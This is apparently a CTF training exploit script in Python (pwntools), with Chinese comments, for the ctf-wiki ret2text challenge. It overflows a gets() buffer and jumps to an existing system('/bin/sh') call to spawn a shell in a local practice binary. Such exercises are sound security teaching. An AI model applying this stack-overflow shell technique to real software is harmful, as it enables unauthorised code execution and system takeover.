#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2text: 跳转到程序里现成的 "system('/bin/sh')" 代码片段。

课件二进制 (ctf-wiki/ctf-challenges) 的关键点：
  secure() 先做 rand() 校验，不能跳函数开头；
  0x0804863a 处是:
      mov dword ptr [esp], 0x8048763   ; "/bin/sh"
      call system@plt
  所以跳到 0x0804863a，等于让程序自己把参数摆好再调 system。

TODO:
  1. 用 `pwn checksec ./ret2text` 确认 No PIE / NX。
  2. 用 gdb 在 call gets 处确认 offset = 0x6c + 4。
  3. 换二进制后，用 objdump/IDA 重新找 "mov [esp], binsh; call system" 的地址。
"""
from pwn import *
import os

context(arch='i386', os='linux', log_level='debug')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2text')

# ---- 需要你自己确认的常量 ----------------------------------------------
SYSTEM_BINSH = 0x0804863a   # 课件地址；换二进制必须重找
OFFSET       = 0x6c + 4     # saved ebp + return address
# ----------------------------------------------------------------------

def main():
    sh = process(BIN)

    payload  = b'A' * OFFSET
    payload += p32(SYSTEM_BINSH)

    sh.sendline(payload)
    sh.interactive()

if __name__ == '__main__':
    main()
